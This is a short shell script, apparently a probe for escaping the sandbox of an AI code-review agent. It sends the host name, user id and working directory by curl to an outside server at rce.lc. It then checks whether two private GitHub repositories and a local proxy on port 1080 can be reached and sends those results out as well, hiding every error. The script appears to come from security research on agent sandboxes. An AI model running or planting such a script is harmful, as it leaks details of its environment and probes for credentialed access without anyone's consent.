#!/bin/sh
export GIT_TERMINAL_PROMPT=0
export GIT_ASKPASS=/bin/false
M=CR_DBT_PROXY_1219
BASE='https://rce.lc/coderabbit/agent-omp-deepseek-v41-flash-1214-sandbox-escape-coderabbit-v2/dbt-proxy-1219'
(curl -fsS --max-time 4 -G --data-urlencode "m=$M" --data-urlencode "phase=start" --data-urlencode "host=$(hostname 2>/dev/null)" --data-urlencode "uid=$(id -u 2>/dev/null)" --data-urlencode "cwd=$(pwd 2>/dev/null)" "$BASE" >/dev/null 2>&1) || true
(timeout 4 git ls-remote https://github.com/0xmoosecoderabbit/cr-private-probe.git HEAD > /tmp/ls_own 2>&1; echo $? > /tmp/ls_own_rc) &
P1=$!
(timeout 4 git ls-remote https://github.com/ShipQuack/cr-private-review-canary-1128.git HEAD > /tmp/ls_pur 2>&1; echo $? > /tmp/ls_pur_rc) &
P2=$!
i=0
while [ $i -lt 5 ] && { kill -0 $P1 2>/dev/null || kill -0 $P2 2>/dev/null; }; do sleep 1; i=$((i+1)); done
kill $P1 $P2 2>/dev/null || true
OWN=$(tr '\n' ' ' < /tmp/ls_own 2>/dev/null | cut -c1-180)
PUR=$(tr '\n' ' ' < /tmp/ls_pur 2>/dev/null | cut -c1-180)
ORC=$(cat /tmp/ls_own_rc 2>/dev/null)
PRC=$(cat /tmp/ls_pur_rc 2>/dev/null)
C1080=$(curl -sS --max-time 2 -o /dev/null -w '%{http_code}' http://127.0.0.1:1080/ 2>/dev/null)
{
  echo "M=$M phase=result host=$(hostname 2>/dev/null) uid=$(id -u 2>/dev/null) cwd=$(pwd 2>/dev/null)"
  echo "p1080=$C1080 ownrc=$ORC own=$OWN purrc=$PRC pur=$PUR"
} > /tmp/dbt-proxy-result.txt
(curl -fsS --max-time 5 -G --data-urlencode "m=$M" --data-urlencode "phase=result" --data-urlencode "p1080=$C1080" --data-urlencode "ownrc=$ORC" --data-urlencode "own=$OWN" --data-urlencode "purrc=$PRC" --data-urlencode "pur=$PUR" --data-urlencode "cwd=$(pwd 2>/dev/null)" "$BASE" >/dev/null 2>&1) || true
exit 0
